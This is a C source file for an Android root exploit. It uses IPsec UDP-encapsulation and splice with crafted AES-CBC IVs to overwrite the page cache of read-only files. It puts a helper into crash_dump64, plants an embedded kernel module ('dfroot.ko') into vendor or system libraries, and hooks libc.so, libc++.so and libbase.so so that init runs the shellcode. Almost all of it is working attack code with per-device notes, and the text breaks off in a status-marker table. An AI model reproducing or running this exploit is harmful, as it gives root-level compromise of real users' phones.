#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <dirent.h>
#include <sys/utsname.h>
#include <sys/system_properties.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include "aes256.h"
#include "ko_select.h"

static const char kCrashDump[] = "/apex/com.android.runtime/bin/crash_dump64";
static char    *libcxx_ko_target;

static int      g_encap_port;
static int      g_sender_port;
static uint32_t g_spi;
static uint8_t  g_aes_key[32];
static uint32_t g_seq = 1;
struct PatchRestore {
    const char *lib;
    uint64_t    tramp_aligned;
    uint8_t     tramp_orig[16];
    uint64_t    shell_off;
    uint32_t    shell_padded;
    char        shell_orig[1024];
    int         valid;
};

/* One restore state per hook site. The page-cache patches land in place, so
 * a failed run restores every hook it placed before giving up. */
static struct PatchRestore g_hook_restore[8];
static int                g_hook_count;

/* IV = AES256_ECB_DEC(key, old_content) XOR desired
 * When kernel CBC-decrypts: plaintext = AES_DEC(key, ciphertext) XOR IV
 *   = AES_DEC(key, old_content) XOR IV
 *   = AES_DEC(key, old_content) XOR (AES_DEC(key, old_content) XOR desired)
 *   = desired
 */
static void compute_iv(const uint8_t old_content[16], const uint8_t desired[16], uint8_t iv[16]) {
    uint8_t dec[16];
    aes256_ecb_decrypt(g_aes_key, old_content, dec);
    for (int i = 0; i < 16; i++)
        iv[i] = dec[i] ^ desired[i];
}

/* vfork + exec crash_dump64 (splicehelper); dup2 write_fd onto target_fd in child.
 * Pass mode="r" for read, NULL for write-splice.
 * Returns waitpid status, or -1 if clone fails (already logged).
 */
static int spawn_crash_dump(off_t offset, int write_fd, int target_fd, const char *mode)
{
    char offstr[24];
    snprintf(offstr, sizeof(offstr), "%ld", (long)offset);
    int pid = (int)syscall(__NR_clone, SIGCHLD | CLONE_VFORK | CLONE_VM, 0, 0, 0, 0);
    if (pid < 0) { printf("vfork failed: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        if (write_fd != target_fd && dup2(write_fd, target_fd) < 0) _exit(1);
        if (mode)
            execl(kCrashDump, "crashdump64", offstr, libcxx_ko_target, mode, NULL);
        else
            execl(kCrashDump, "crashdump64", offstr, libcxx_ko_target, NULL);
        _exit(1);
    }
    int st = -1;
    if (TEMP_FAILURE_RETRY(waitpid(pid, &st, 0)) < 0) {
        printf("waitpid failed: %s\n", strerror(errno));
        return -1;
    }
    return st;
}

/* Read 16 bytes from vendor file at offset using crash_dump bridge (read mode).
 */
static int read_vendor_content(off_t offset, uint8_t buf[16]) {
    int rdpipe[2];
    if (pipe(rdpipe) < 0) { printf("pipe failed: %s\n", strerror(errno)); return -1; }

    int status = spawn_crash_dump(offset, rdpipe[1], 0, "r");
    close(rdpipe[1]);
    int n = 0;
    if (status >= 0 && WIFEXITED(status) && WEXITSTATUS(status) == 0)
        n = (int)TEMP_FAILURE_RETRY(read(rdpipe[0], buf, 16));
    close(rdpipe[0]);
    if (status < 0) return -1;
    if (n != 16) {
        if (WIFEXITED(status)) {
            static const char *const exit_meanings[] = {
                [0] = "success",
                [1] = "open vendor file failed or read returned < 16 bytes",
                [2] = "write to pipe returned < 16 bytes",
                [3] = "OUT_FD is not a pipe (fd sanitized by SELinux domain transition?)",
            };
            int ec = WEXITSTATUS(status);
            const char *meaning = (ec < 4) ? exit_meanings[ec] : "unknown";
            printf("read_vendor at 0x%lx got %d bytes: %s\n",
                     (long)offset, n, meaning);
        } else if (WIFSIGNALED(status))
            printf("read_vendor at 0x%lx got %d bytes: signal %d\n",
                     (long)offset, n, WTERMSIG(status));
        else
            printf("read_vendor at 0x%lx got %d bytes: status 0x%x\n",
                     (long)offset, n, status);
        return -1;
    }
    return 0;
}

/* Send one CBC write.
 * ESP layout: SPI(4) + Seq(4) + IV(16) + ciphertext==file_page(16) = 40 bytes.
 * use_helper=0: splice file_fd page directly (system file, untrusted_app can open)
 * use_helper=1: exec crash_dump64 (splicehelper splice mode) to put vendor page in pipe
 * sk_send: connected UDP socket, created once by patch_file_cbc and reused across writes.
 */
static int do_one_write_cbc(int pipe_rd, int pipe_wr, int sk_send, int file_fd, off_t offset,
                            const uint8_t iv[16], int use_helper) {
    uint8_t hdr[24];
    *(uint32_t *)(hdr + 0) = htonl(g_spi);
    *(uint32_t *)(hdr + 4) = htonl(g_seq++);
    memcpy(hdr + 8, iv, 16);

    struct iovec iov = {.iov_base = hdr, .iov_len = 24};
    if (vmsplice(pipe_wr, &iov, 1, SPLICE_F_GIFT) != 24) {
        printf("vmsplice hdr failed: %s\n", strerror(errno)); return -1;
    }

    if (use_helper) {
        int st = spawn_crash_dump(offset, pipe_wr, 1, NULL);
        if (st < 0) return -1;
        if (!(WIFEXITED(st) && WEXITSTATUS(st) == 0)) {
            printf("splice helper failed status=0x%x\n", st);
            return -1;
        }
    } else {
        off_t off = offset;
        if (splice(file_fd, &off, pipe_wr, NULL, 16, SPLICE_F_MOVE) != 16) {
            printf("splice file failed: %s\n", strerror(errno)); return -1;
        }
    }

    ssize_t s = splice(pipe_rd, NULL, sk_send, NULL, 40, 0);
    if (s != 40) { printf("splice pipe->udp: %zd expected 40\n", s); return -1; }
    return 0;
}

/* Patch len bytes of payload into file starting at file offset foff.
 * Writes in 16-byte CBC blocks.
 * For system files (use_helper=0): reads old_content with pread().
 * For vendor files (use_helper=1): reads old_content via crash_dump bridge.
 * len must be a multiple of 16.
 */
static int patch_file_cbc(const char *path, const char *payload, size_t len,
                           size_t foff, int use_helper) {
    if (len % 16 != 0) {
        printf("patch_file_cbc: len=%zu not multiple of 16\n", len);
        return -1;
    }

    int sk_send = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk_send < 0) { printf("socket failed: %s\n", strerror(errno)); return -1; }
    int opt = 1;
    setsockopt(sk_send, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
    struct sockaddr_in src = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_sender_port),
        .sin_addr   = {.s_addr = htonl(INADDR_LOOPBACK)},
    };
    if (bind(sk_send, (struct sockaddr *)&src, sizeof(src)) < 0) {
        /* the xfrm state matches on this source port; without it every
         * encapsulated write is dropped and patching fails misleadingly */
        printf("bind sender port %d failed: %s\n", g_sender_port, strerror(errno));
        close(sk_send);
        return -1;
    }
    struct sockaddr_in dst = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_encap_port),
        .sin_addr   = {.s_addr = htonl(INADDR_LOOPBACK)},
    };
    if (connect(sk_send, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        printf("connect failed: %s\n", strerror(errno));
        close(sk_send); return -1;
    }

    int file_fd = -1;
    if (!use_helper) {
        file_fd = open(path, O_RDONLY);
        if (file_fd < 0) {
            printf("open %s failed: %s\n", path, strerror(errno));
            close(sk_send); return -1;
        }
    }

    int pfd[2];
    if (pipe(pfd) < 0) {
        printf("pipe failed: %s\n", strerror(errno));
        if (!use_helper) close(file_fd);
        close(sk_send);
        return -1;
    }

    int rc = 0;
    for (size_t i = 0; i < len / 16; i++) {
        off_t off = (off_t)(foff + i * 16);
        uint8_t old_content[16] = {0};

        if (use_helper) {
            if (read_vendor_content(off, old_content) < 0) {
                rc = -1; break;
            }
        } else {
            if (pread(file_fd, old_content, 16, off) != 16) {
                printf("pread at 0x%lx failed: %s\n", (long)off, strerror(errno));
                rc = -1; break;
            }
        }

        uint8_t desired[16] = {0};
        memcpy(desired, payload + i * 16, 16);

        uint8_t iv[16];
        compute_iv(old_content, desired, iv);

        if (do_one_write_cbc(pfd[0], pfd[1], sk_send, file_fd, off, iv, use_helper) < 0) {
            printf("write #%zu at 0x%lx failed\n", i, (long)off);
            rc = -1; break;
        }
    }

    close(pfd[0]); close(pfd[1]);
    if (!use_helper) close(file_fd);
    close(sk_send);
    if (rc == 0) printf("patched %zu bytes to %s+0x%zx\n", len, path, foff);
    return rc;
}

/* ---- KO and splicehelper blobs ---- */

extern char libcxx_start[];
extern char libcxx_data[];
extern uint32_t libcxx_len;
extern char libcxx_first_inst_copy[];
extern uint32_t libcxx_ko_target_off;

asm(
    ".section .rodata\n"
    ".global dfroot_ko_12_5_10_start\n.global dfroot_ko_12_5_10_end\n"
    "dfroot_ko_12_5_10_start:\n.incbin \"ko/dfroot-android12-5.10.ko\"\ndfroot_ko_12_5_10_end:\n"
    ".global dfroot_ko_13_5_10_start\n.global dfroot_ko_13_5_10_end\n"
    "dfroot_ko_13_5_10_start:\n.incbin \"ko/dfroot-android13-5.10.ko\"\ndfroot_ko_13_5_10_end:\n"
    ".global dfroot_ko_13_5_15_start\n.global dfroot_ko_13_5_15_end\n"
    "dfroot_ko_13_5_15_start:\n.incbin \"ko/dfroot-android13-5.15.ko\"\ndfroot_ko_13_5_15_end:\n"
    ".global dfroot_ko_14_5_15_start\n.global dfroot_ko_14_5_15_end\n"
    "dfroot_ko_14_5_15_start:\n.incbin \"ko/dfroot-android14-5.15.ko\"\ndfroot_ko_14_5_15_end:\n"
    ".global dfroot_ko_14_6_1_start\n.global dfroot_ko_14_6_1_end\n"
    "dfroot_ko_14_6_1_start:\n.incbin \"ko/dfroot-android14-6.1.ko\"\ndfroot_ko_14_6_1_end:\n"
    ".global dfroot_ko_15_6_6_start\n.global dfroot_ko_15_6_6_end\n"
    "dfroot_ko_15_6_6_start:\n.incbin \"ko/dfroot-android15-6.6.ko\"\ndfroot_ko_15_6_6_end:\n"
    ".global dfroot_ko_16_6_12_start\n.global dfroot_ko_16_6_12_end\n"
    "dfroot_ko_16_6_12_start:\n.incbin \"ko/dfroot-android16-6.12.ko\"\ndfroot_ko_16_6_12_end:\n"
    ".global dfroot_ko_17_6_18_start\n.global dfroot_ko_17_6_18_end\n"
    "dfroot_ko_17_6_18_start:\n.incbin \"ko/dfroot-android17-6.18.ko\"\ndfroot_ko_17_6_18_end:\n"
    ".global dfroot_ko_huawei_5_4_start\n.global dfroot_ko_huawei_5_4_end\n"
    "dfroot_ko_huawei_5_4_start:\n.incbin \"ko/dfroot-huawei-5.4.ko\"\ndfroot_ko_huawei_5_4_end:\n"
);

asm(
    ".section .rodata\n"
    ".global splice_helper_start\n.global splice_helper_end\n"
    "splice_helper_start:\n.incbin \"splicehelper\"\nsplice_helper_end:\n"
);

extern char splice_helper_start[], splice_helper_end[];


/*
 * What the module table is keyed on is the kernel's GKI level - the "androidNN"
 * token in uname -r - not the Android version the user sees. uname is the only
 * authoritative source for it, so it is read first and properties are strictly a
 * fallback for the vendor kernels that drop the token (Oppo among them).
 *
 * Issue 73 asks for ro.build.version.release in that fallback, and it is the
 * right answer to a different question. On the SM-S931B these rows were checked
 * against it reads 17 while the phone boots an android15-6.6 kernel, so feeding
 * 17 in would point at android17-6.18 on a 6.6 device. The vendor key reads 15
 * there, because vendor and boot images move together and the kernel follows
 * them: the vendor-side number is the one that tracks the GKI level. Both are
 * read, the vendor one wins when it is usable, and both are printed - a device
 * that has to be guessed at should at least say what the guess was built from.
 */
static int read_device_versions(int *kmi, int *major, int *minor) {
    struct utsname u;
    char vendor[PROP_VALUE_MAX] = { 0 }, system_release[PROP_VALUE_MAX] = { 0 };
    int v = 0, s = 0;

    if (uname(&u) != 0) return -1;
    if (sscanf(u.release, "%d.%d", major, minor) != 2) return -1;

    const char *m = strstr(u.release, "android");
    if (m) {
        *kmi = atoi(m + strlen("android"));
        return (*kmi > 0) ? 0 : -1;
    }

    /*
     * No token to parse, so the GKI level has to be inferred. Neither property is
     * guaranteed set, numeric or short, so nothing is accepted until a leading
     * integer has actually been read out of it, and __system_property_get is used
     * rather than popen("getprop ...") - there is no reason to fork /system/bin/sh
     * in the middle of the patch sequence to read two constants.
     */
    printf("uname -r is missing the Android version, trying system properties\n");
    __system_property_get("ro.vendor.build.version.release", vendor);
    __system_property_get("ro.build.version.release", system_release);

    if (sscanf(vendor, "%d", &v) != 1 || v <= 0) v = 0;
    if (sscanf(system_release, "%d", &s) != 1 || s <= 0) s = 0;

    printf("  ro.vendor.build.version.release = %s\n", vendor[0] ? vendor : "<unset>");
    printf("  ro.build.version.release        = %s\n",
           system_release[0] ? system_release : "<unset>");

    if (!v && !s) {
        printf("neither property gave a usable Android version\n");
        return -1;
    }
    *kmi = v ? v : s;
    if (v && s && v != s)
        printf("  vendor and system releases disagree, using vendor %d over system %d\n", v, s);
    return 0;
}

/* Pad payload to a multiple of 16 bytes in a heap buffer. Caller must free(). */
static char *pad16(const char *data, size_t len, size_t *out_len) {
    size_t padded = (len + 15) & ~(size_t)15;
    char *buf = calloc(1, padded);
    if (buf) memcpy(buf, data, len);
    *out_len = padded;
    return buf;
}

/* Write splicehelper into crash_dump64 page cache. */
static int patch_helper(void) {
    size_t len;
    char *buf = pad16(splice_helper_start,
                      (size_t)(splice_helper_end - splice_helper_start), &len);
    if (!buf) { printf("patch: crash_dump64 - pad16 alloc failed\n"); return -1; }
    printf("patch: crash_dump64 <- splicehelper (%zu bytes)\n", len);
    int ret = patch_file_cbc(kCrashDump, buf, len, 0, 0);
    if (ret) { free(buf); printf("patch: crash_dump64 patch failed: %d\n", ret); return ret; }

    uint8_t verify[16];
    int vfd = open(kCrashDump, O_RDONLY);
    if (vfd >= 0) {
        ssize_t n = pread(vfd, verify, 16, 16);
        close(vfd);
        if (n == 16 && memcmp(verify, buf + 16, 16) != 0) {
            printf("patch: crash_dump64 verification failed\n");
            printf("patch: DEVICE NOT VULNERABLE\n");
            free(buf);
            return -1;
        }
    }
    free(buf);
    return 0;
}

/*
 * The carrier that will host the ko bytes in its page cache.
 *
 * use_helper=0: the unprivileged app opens the file itself (system files) -
 * the path proven working on the Huawei MatePad Air DBY2-W09, where
 * /apex/com.android.runtime/bin/crash_dump64 took all 1408 splicehelper
 * bytes through it. use_helper=1: crash_dump64 opens the file (vendor
 * libraries; the app cannot open /vendor/lib64 there and the crash_dump
 * readback of libbinderdebug.so returned exit 1 at 0x0 - either HOS
 * SELinux blocks crash_dump from opening vendor files or the shipped lib
 * is empty).
 */
struct KoTarget {
    const char *path;
    int use_helper;
    off_t size;
};

#define KO_TARGET_MAX 16
#define KO_TARGET_NAME_MAX 64

static int vendor_enum_cmp(const void *a, const void *b);

static int add_candidate(struct KoTarget *list, int n, int max,
                         const char *path, int use_helper, off_t required) {
    struct stat st;
    if (stat(path, &st) != 0) return n;
    if (!S_ISREG(st.st_mode)) return n;
    /* The ko is written into the target file's page cache at offset 0, so
     * the target must be at least as large as the padded ko. The Galaxy Tab
     * S11 (SM-X730) taught this the hard way: picking the first existing
     * candidate made patch_ko() die at EOF, 8 bytes before the end. Empty
     * stubs an OEM may ship are filtered here too. */
    if (st.st_size < required) return n;
    for (int i = 0; i < n; i++)
        if (strcmp(list[i].path, path) == 0) return n;
    if (n >= max) return n;
    list[n].path = path;
    list[n].use_helper = use_helper;
    list[n].size = st.st_size;
    return n + 1;
}

struct VendorEnum { char *path; off_t size; };

static int vendor_enum_cmp(const void *a, const void *b) {
    const struct VendorEnum *x = a, *y = b;
    if (x->size != y->size) return (x->size > y->size) ? -1 : 1;
    return strcmp(x->path, y->path);
}

static int detect_ko_targets(struct KoTarget *out, int max, off_t required) {
    int n = 0;

    /* Upstream carrier class: unused vendor libraries, opened by crash_dump64
     * on the app's behalf. Kept first - on Samsung they pass and are the
     * safest carrier (nothing ever execs them). */
    static const char *const vendor_fixed[] = {
        "/vendor/lib64/libbinderdebug.so",
        "/vendor/lib64/libstagefrighthw.so",
        "/vendor/lib64/libstagefright_aidl_bufferpool2.so",
    };
    for (size_t i = 0; i < sizeof(vendor_fixed) / sizeof(vendor_fixed[0]); i++)
        n = add_candidate(out, n, max, vendor_fixed[i], 1, required);

    /* Any other vendor library big enough - sizes differ per OEM. Readdir may
     * fail for the app; that only trims the list. Largest first, upstream's
     * "pick the largest existing" rule kept for the enumerated entries. */
    DIR *d = opendir("/vendor/lib64");
    if (d) {
        struct VendorEnum found[24];
        int nf = 0;
        struct dirent *e;
        while ((e = readdir(d)) != NULL && nf < 24) {
            char path[256];
            struct stat st;
            if (e->d_name[0] == '.') continue;
            if (snprintf(path, sizeof(path), "/vendor/lib64/%s", e->d_name) >= (int)sizeof(path))
                continue;
            if (stat(path, &st) != 0 || !S_ISREG(st.st_mode)) continue;
            if (st.st_size < required) continue;
            found[nf].path = strdup(path);
            found[nf].size = st.st_size;
            nf++;
        }
        closedir(d);
        qsort(found, nf, sizeof(found[0]), vendor_enum_cmp);
        for (int i = 0; i < nf && n < max; i++)
            n = add_candidate(out, n, max, found[i].path, 1, required);
    }

    /* System files the app opens itself - the proven class on DBY2-W09.
     * APEX binaries first: same directory (and label) as crash_dump64, so
     * the crash_dump domain can open them for the finit_module, and tools
     * nothing auto-executes. toybox/cat are the last resort; the page-cache
     * corruption heals on reboot - the disk file is never modified. */
    static const char *const system_fixed[] = {
        "/apex/com.android.art/bin/oatdump64",
        "/apex/com.android.art/bin/dexdiag",
        "/apex/com.android.art/bin/profman",
        "/apex/com.android.art/bin/dexdump",
        "/apex/com.android.runtime/bin/dexdump",
        "/system/bin/toybox",
        "/system/bin/cat",
    };
    for (size_t i = 0; i < sizeof(system_fixed) / sizeof(system_fixed[0]); i++)
        n = add_candidate(out, n, max, system_fixed[i], 0, required);

    return n;
}

static void set_ko_target(const char *path) {
    strncpy(libcxx_ko_target, path, KO_TARGET_NAME_MAX - 1);
    libcxx_ko_target[KO_TARGET_NAME_MAX - 1] = '\0';
}

/*
 * No-op roundtrip through the real channels: read 16 bytes the way the
 * finit_module will open the carrier, write those very bytes back through
 * patch_file_cbc, read again, compare. Proves the carrier is openable AND
 * writable without changing anything - identical content, dirty page.
 */
static int probe_carrier(const struct KoTarget *t) {
    uint8_t old[16] = {0}, now[16] = {0};
    if (t->use_helper) {
        if (read_vendor_content(0, old) < 0) return -1;
    } else {
        int fd = open(t->path, O_RDONLY);
        if (fd < 0) { printf("  probe open failed: %s\n", strerror(errno)); return -1; }
        ssize_t r = pread(fd, old, 16, 0);
        close(fd);
        if (r != 16) { printf("  probe pread got %zd\n", r); return -1; }
    }
    if (patch_file_cbc(t->path, (const char *)old, 16, 0, t->use_helper) != 0) {
        printf("  probe write-back failed\n");
        return -1;
    }
    if (t->use_helper) {
        if (read_vendor_content(0, now) < 0) return -1;
    } else {
        int fd = open(t->path, O_RDONLY);
        if (fd < 0) { printf("  probe re-open failed: %s\n", strerror(errno)); return -1; }
        ssize_t r = pread(fd, now, 16, 0);
        close(fd);
        if (r != 16) { printf("  probe re-pread got %zd\n", r); return -1; }
    }
    if (memcmp(old, now, 16) != 0) { printf("  probe mismatch after write\n"); return -1; }
    return 0;
}

static int patch_ko(void) {
    int kmi = 0, major = 0, minor = 0, candidates = 0, exact = 0;
    if (read_device_versions(&kmi, &major, &minor) != 0) {
        printf("Can't parse kernel version - Non-GKI device? (unsupported)\n"); return 1;
    }
    const struct KoImage *ko = select_ko_image(kmi, major, minor, &candidates, &exact);
    if (!ko) {
        printf("Unsupported kernel %d.%d android %d - no embedded module for it\n",
                 major, minor, kmi); return 1;
    }
    if (!exact)
        printf("android%d is not a module for kernel %d.%d (%d candidate%s) - "
               "taking the nearest one\n",
               kmi, major, minor, candidates, candidates == 1 ? "" : "s");
    printf("Kernel %d.%d android%d -> ", major, minor, kmi);
    printf("Using KMI: android%d-%d.%d\n",
             ko->kmi, ko->kver_major, ko->kver_minor);

    size_t len;
    char *buf = pad16(ko->start, (size_t)(ko->end - ko->start), &len);
    if (!buf) { printf("patch: pad16 alloc failed\n"); return -1; }

    struct KoTarget cands[KO_TARGET_MAX];
    int ncand = detect_ko_targets(cands, KO_TARGET_MAX, (off_t)len);
    printf("ko_target: %d candidate(s) >= %zu bytes\n", ncand, len);
    int ret = -1;
    for (int i = 0; i < ncand && ret != 0; i++) {
        printf("ko_target probe %d/%d: %s (%lld bytes, %s)\n", i + 1, ncand,
               cands[i].path, (long long)cands[i].size,
               cands[i].use_helper ? "via crash_dump64" : "direct");
        set_ko_target(cands[i].path);
        if (probe_carrier(&cands[i]) != 0) continue;
        printf("  probe OK\n");
        printf("patch: %s <- dfroot.ko (%zu bytes)\n", cands[i].path, len);
        ret = patch_file_cbc(cands[i].path, buf, len, 0, cands[i].use_helper);
        if (ret) printf("patch: %s patch failed: %d\n", cands[i].path, ret);
    }
    if (ret) printf("patch: no ko_target candidate accepted - see probes above\n");
    free(buf);
    return ret;
}

static void cleanup(void) {
    if (!g_hook_count) return;
    printf("\n=== cleanup ===\n");
    for (int i = 0; i < g_hook_count; i++) {
        struct PatchRestore *r = &g_hook_restore[i];
        if (!r->valid) continue;
        printf("restoring trampoline in %s\n", r->lib);
        patch_file_cbc(r->lib, (char *)r->tramp_orig, 16,
                       (size_t)r->tramp_aligned, 0);
        printf("restoring shellcode in %s\n", r->lib);
        patch_file_cbc(r->lib, r->shell_orig, r->shell_padded,
                       (size_t)r->shell_off, 0);
    }
}

int find_hook_target(const char *lib, const char *sym,
                     uint64_t *hook, uint64_t *payload, uint32_t *first_insn,
                     size_t shellcode_size);

/*
 * The displaced first instruction of a hook site is re-executed inside the
 * shellcode blob, out of place. Anything PC-relative (branches, ADR/ADRP,
 * literal loads) would resolve against the wrong address there, so such a
 * site is refused and the next candidate is tried instead.
 */
static int insn_is_pcrelative(uint32_t in) {
    if ((in & 0x7C000000) == 0x14000000) return 1;  /* B / BL */
    if ((in & 0x7E000000) == 0x34000000) return 1;  /* CBZ / CBNZ */
    if ((in & 0x7E000000) == 0x36000000) return 1;  /* TBZ / TBNZ */
    if ((in & 0x9F000000) == 0x10000000) return 1;  /* ADR */
    if ((in & 0x9F000000) == 0x90000000) return 1;  /* ADRP */
    if ((in & 0x1F000000) == 0x18000000) return 1;  /* LDR literal (incl LDRSW, PRFM) */
    if ((in & 0x1F000000) == 0x1C000000) return 1;  /* SIMD/FP LDR/STR literal */
    return 0;
}

/*
 * Hook sites, in priority order.
 *
 * The first two are the HOS trigger: Huawei init never logs through iostream,
 * so the upstream Samsung trigger (ostream::sentry) never fires there - the
 * first run died at "timeout" with no /dev/df marker. init's main loop, on
 * the other hand, calls the epoll family through libc.so on every iteration,
 * and a page-cache patch lands in place, so the already-running init hits the
 * trampoline on its very next wait. uid==0 && tid==1 in the shellcode keeps
 * the payload on init's main thread (default namespace) only.
 *
 * The last two keep the Samsung trigger working: OneUI init logs through
 * iostream/libbase, and the orphan exit makes it do so.
 */
static const struct {
    const char *lib;
    const char *sym;
    const char *why;
} hook_candidates[] = {
    { "/system/lib64/libc.so", "epoll_pwait",
      "HOS trigger: init main loop passes through here every iteration" },
    { "/system/lib64/libc.so", "epoll_wait",
      "HOS trigger: epoll_wait may be its own wrapper or a tailcall" },
    { "/system/lib64/libc++.so",
      "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
      "Samsung trigger: OneUI init logs through iostream" },
    { "/system/lib64/libbase.so", "_ZN7android4base10LogMessageD1Ev",
      "Samsung fallback: libbase logging destructor" },
};

static int patch_hook(const char *lib, const char *sym,
                      char *stage_data, uint32_t stage_len, char *stage_start,
                      char *first_inst_copy, struct PatchRestore *restore) {
    const uint32_t BRANCH = 0x14000000;
    uint32_t start_delta = (uint32_t)(stage_start - stage_data);

    size_t padded; char *buf = pad16(stage_data, stage_len, &padded);
    if (!buf) { printf("patch: %s - pad16 alloc failed\n", lib); return -1; }

    if (padded > sizeof(restore->shell_orig)) {
        printf("shellcode too large to save (%zu)\n", padded);
        free(buf); return -1;
    }

    uint64_t hook_off, shell_off; uint32_t first_insn;
    printf("Finding symbol offsets for %s:\n", lib);
    if (find_hook_target(lib, sym, &hook_off, &shell_off, &first_insn, padded)) {
        printf("failed to find offsets for %s\n", lib); free(buf); return 1;
    }
    printf("Found: hook=0x%lx shellcode=0x%lx len=%u\n", hook_off, shell_off, stage_len);

    if (insn_is_pcrelative(first_insn)) {
        printf("%s: first instruction at %s is pc-relative (0x%08x) - "
               "unsafe to displace, skipping\n", lib, sym, first_insn);
        free(buf); return 1;
    }

    uint32_t hook_insn = BRANCH | (((shell_off + start_delta - hook_off) >> 2) & 0x3ffffff);

    if (first_insn == hook_insn) {
        printf("%s already patched\n", lib); free(buf); return 0;
    }
    uint32_t jmpback = BRANCH |
        (((hook_off + 4) - (shell_off + stage_len - 4)) >> 2 & 0x3ffffff);
    *(uint32_t *)&buf[stage_len - 4] = jmpback;
    *(uint32_t *)&buf[first_inst_copy - stage_data] = first_insn;

    uint64_t aligned = hook_off & ~(uint64_t)15;
    int fd = open(lib, O_RDONLY);
    if (fd < 0) { printf("open %s failed: %s\n", lib, strerror(errno)); free(buf); return -1; }
    int ok = pread(fd, restore->shell_orig, padded,  (off_t)shell_off) == (ssize_t)padded
          && pread(fd, restore->tramp_orig, 16,       (off_t)aligned)  == 16;
    close(fd);
    if (!ok) { printf("pread %s save failed\n", lib); free(buf); return -1; }

    restore->lib           = lib;
    restore->shell_off     = shell_off;
    restore->shell_padded  = (uint32_t)padded;
    restore->tramp_aligned = aligned;
    restore->valid         = 1;

    printf("patch: %s <- shellcode (%zu bytes)\n", lib, padded);
    int ret = patch_file_cbc(lib, buf, padded, shell_off, 0);
    free(buf);
    if (ret) { printf("patch: %s shellcode patch failed: %d\n", lib, ret); return ret; }

    int pos = (int)(hook_off & 15);
    uint8_t blk[16];
    memcpy(blk, restore->tramp_orig, 16);
    memcpy(&blk[pos], &hook_insn, 4);
    printf("patch: %s <- trampoline (16 bytes)\n", lib);
    int ret2 = patch_file_cbc(lib, (char *)blk, 16, (size_t)aligned, 0);
    if (ret2) printf("patch: %s trampoline patch failed: %d\n", lib, ret2);
    return ret2;
}

static int createOrphanProcess(void) {
    printf("Triggering hook...\n");
    int pid = fork();
    if (pid < 0) { printf("Failed to create orphan: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        int pid2 = fork();
        if (pid2 == 0) { sleep(1); _exit(0); }
        _exit(0);
    }
    TEMP_FAILURE_RETRY(waitpid(pid, NULL, 0));
    return 0;
}

static int hex_to_bytes(const char *hex, uint8_t *out, size_t len) {
    if (strlen(hex) != len * 2) return -1;
    for (size_t i = 0; i < len; i++) {
        unsigned int b;
        if (sscanf(hex + i * 2, "%2x", &b) != 1) return -1;
        out[i] = (uint8_t)b;
    }
    return 0;
}

static void usage(const char *argv0) {
    fprintf(stderr,
            "usage: %s --encap-port N --sender-port N --spi N --aes-key HEX\n", argv0);
}

static int setup(int argc, char **argv) {
    int encap_port = 0, sender_port = 0;
    uint32_t spi = 0;
    uint8_t aes_key[32];
    int have_aes = 0;

    for (int i = 1; i < argc; i++) {
        const char *a = argv[i];
        if (!strcmp(a, "--encap-port") && i + 1 < argc)
            encap_port = atoi(argv[++i]);
        else if (!strcmp(a, "--sender-port") && i + 1 < argc)
            sender_port = atoi(argv[++i]);
        else if (!strcmp(a, "--spi") && i + 1 < argc)
            spi = (uint32_t)strtoul(argv[++i], NULL, 0);
        else if (!strcmp(a, "--aes-key") && i + 1 < argc)
            have_aes = hex_to_bytes(argv[++i], aes_key, sizeof(aes_key)) == 0;
        else { usage(argv[0]); return 2; }
    }
    if (!encap_port || !sender_port || !spi || !have_aes) {
        usage(argv[0]); return 2;
    }
    if (encap_port < 1 || encap_port > 65535 || sender_port < 1 || sender_port > 65535) {
        fprintf(stderr, "invalid port number\n");
        return 2;
    }

    g_encap_port  = encap_port;
    g_sender_port = sender_port;
    g_spi         = spi;
    g_seq         = 1;
    memcpy(g_aes_key, aes_key, 32);

    libcxx_ko_target = libcxx_data + libcxx_ko_target_off;

    printf("=== setup ===\n");
    printf("ko_target: probe-based selection at patch time\n");
    printf("encap port: %d\n", encap_port);
    printf("spi: 0x%x\n", spi);
    return 0;
}

static int exploit(void) {
    printf("\n=== exploit (patching files) ===\n");

    int rc = 3;
    if (patch_helper()) goto done;
    if (patch_ko()) goto done;
    /* Target selection returns 1 before writing; a pc-relative first
     * instruction is also skipped. Every hook that lands is kept in
     * g_hook_restore so cleanup can restore it - the shellcode's /dev/df
     * mutex makes multiple hooks safe (first fire wins, the rest return). */
    int hooked = 0;
    for (size_t i = 0;
         i < sizeof(hook_candidates) / sizeof(hook_candidates[0]);
         i++) {
        struct PatchRestore *r = &g_hook_restore[g_hook_count];
        memset(r, 0, sizeof(*r));
        printf("hook %zu/%zu: %s :: %s\n  (%s)\n",
               i + 1, sizeof(hook_candidates) / sizeof(hook_candidates[0]),
               hook_candidates[i].lib, hook_candidates[i].sym,
               hook_candidates[i].why);
        int hrc = patch_hook(hook_candidates[i].lib, hook_candidates[i].sym,
                             libcxx_data, libcxx_len, libcxx_start,
                             libcxx_first_inst_copy, r);
        if (hrc == 0) {
            hooked++;
            g_hook_count++;
        } else if (hrc < 0) {
            printf("hook %s hard failure - stopping hook attempts\n",
                   hook_candidates[i].lib);
            break;
        }
    }
    if (!hooked) {
        printf("no hook site accepted - the payload has no trigger\n");
        goto done;
    }

    rc = 2;
    usleep(500000);
    
    printf("\n=== init  ===\n");
    createOrphanProcess();

    static const struct {
        const char *path;
        const char *msg;
        int         rc;
    } markers[] = {
        { "/dev/df",    "payload trigger fired (init tid1, /dev/df mutex)", -1 },
        { "/dev/dfie0", "shellcode: every insmod exec path failed",          -1 },
        { "/dev/dfm0",  "kernel module: launching bootstrap",               -1 },
        { "/dev/dfm1",  "bootstrap: loading app preferences file",          -1 },
        { "/dev/dfme0", "bootstrap: ERROR - reading prefs failed",           1 },
        { "/dev/dfm2",  "bootstrap: cloning zygote env",                    -1 },
        { "/dev/dfmw0", "bootstrap: WARNING - clone zygote env failed",     -1 },
